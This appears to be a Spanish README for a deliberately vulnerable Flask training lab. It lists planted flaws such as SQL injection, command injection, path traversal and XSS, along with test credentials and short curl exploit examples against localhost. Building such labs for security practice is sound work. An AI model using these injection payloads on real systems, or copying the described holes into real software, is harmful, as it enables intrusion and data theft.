# 🔓 Flask Vulnerable Lab

Laboratorio intencional vulnerable para práctica de pentesting, análisis de seguridad y análisis forense.

## ⚠️ ADVERTENCIA

**USAR SOLO EN LABORATORIO** - No utilizar en entornos de producción. Ejecutar en máquina aislada sin conexión a redes críticas.

## 🚀 Inicio Rápido

### Windows
```powershell
git clone https://github.com/youruser/flask_vuln_lab.git
cd flask_vuln_lab
.\start.ps1
```

### Linux / Ubuntu
```bash
git clone https://github.com/youruser/flask_vuln_lab.git
cd flask_vuln_lab
chmod +x start.sh
./start.sh
```

**Acceso:** http://localhost:5000

## 📋 Estructura

```
flask_vuln_lab/
├─ app.py              # Servidor Flask vulnerable
├─ setup.py            # Script de inicialización
├─ start.ps1           # Script de inicio Windows
├─ start.sh            # Script de inicio Linux
├─ requirements.txt    # Dependencias Python
├─ README.md           # Este archivo
├─ vuln.db             # BD SQLite (se crea al iniciar)
├─ logs/               # Logs para análisis forense
│  ├─ app.log
│  ├─ sql.log
│  └─ access.log
└─ uploads/            # Archivos subidos
```

## 🔐 Vulnerabilidades

| # | Vulnerabilidad | Endpoint | Tipo |
|---|---|---|---|
| 1 | SQL Injection | `/sqli`, `/login`, `/register`, `/users?search=` | GET/POST |
| 2 | IDOR | `/profile?id=X`, `/api/user/<id>`, `/notes?user_id=X` | GET |
| 3 | Command Injection | `/cmd?cmd=` | GET |
| 4 | Directory Traversal | `/file?path=` | GET |
| 5 | XSS Reflejado | `/xss?msg=` | GET |
| 6 | Insecure Upload | `/upload` | POST |
| 7 | Missing Auth | `/api/users`, `/api/products` | GET |
| 8 | Information Disclosure | `/config`, Headers HTTP | GET |
| 9 | Insecure Deserialization | `/deserialize` | POST |
| 10 | Debug Mode | Stack traces | GET |

## 👤 Credenciales de Prueba

```
admin       / Password123!
jsmith      / Smith2024!
mgarcia     / Garcia@123
dbrown      / Brown123#
alee        / Lee2024!
```

## 🧪 Ejemplos de Exploit

### SQL Injection
```bash
curl "http://localhost:5000/sqli?user=admin' OR '1'='1"
curl "http://localhost:5000/login" -d "username=admin' --&password=x"
```

### Command Injection
```bash
curl "http://localhost:5000/cmd?cmd=whoami"
curl "http://localhost:5000/cmd?cmd=cat+app.py"
```

### IDOR (Acceso a otros usuarios)
```bash
curl "http://localhost:5000/notes?user_id=1"
curl "http://localhost:5000/api/user/2"
```

### Directory Traversal
```bash
curl "http://localhost:5000/file?path=logs/app.log"
```

### XSS
```bash
curl "http://localhost:5000/xss?msg=<script>alert('XSS')</script>"
```

## 🔍 Análisis Forense

Los logs se guardan en `logs/`:
- **app.log** - Log general
- **sql.log** - Queries SQL ejecutadas
- **access.log** - Todas las peticiones HTTP

Ejecutar análisis:
```bash
python3 forensic_analyzer.py
```

## 📚 Referencias

- OWASP Top 10 2021
- CWE (Common Weakness Enumeration)
- CVSS (Common Vulnerability Scoring System)

## 📝 Notas

- Base de datos SQLite en `vuln.db`
- Todas las peticiones se registran en logs
- Debug mode habilitado para análisis
- Ideal para Metasploit, sqlmap, Burp Suite

---

**Propósitos educativos y de seguridad** 🎓
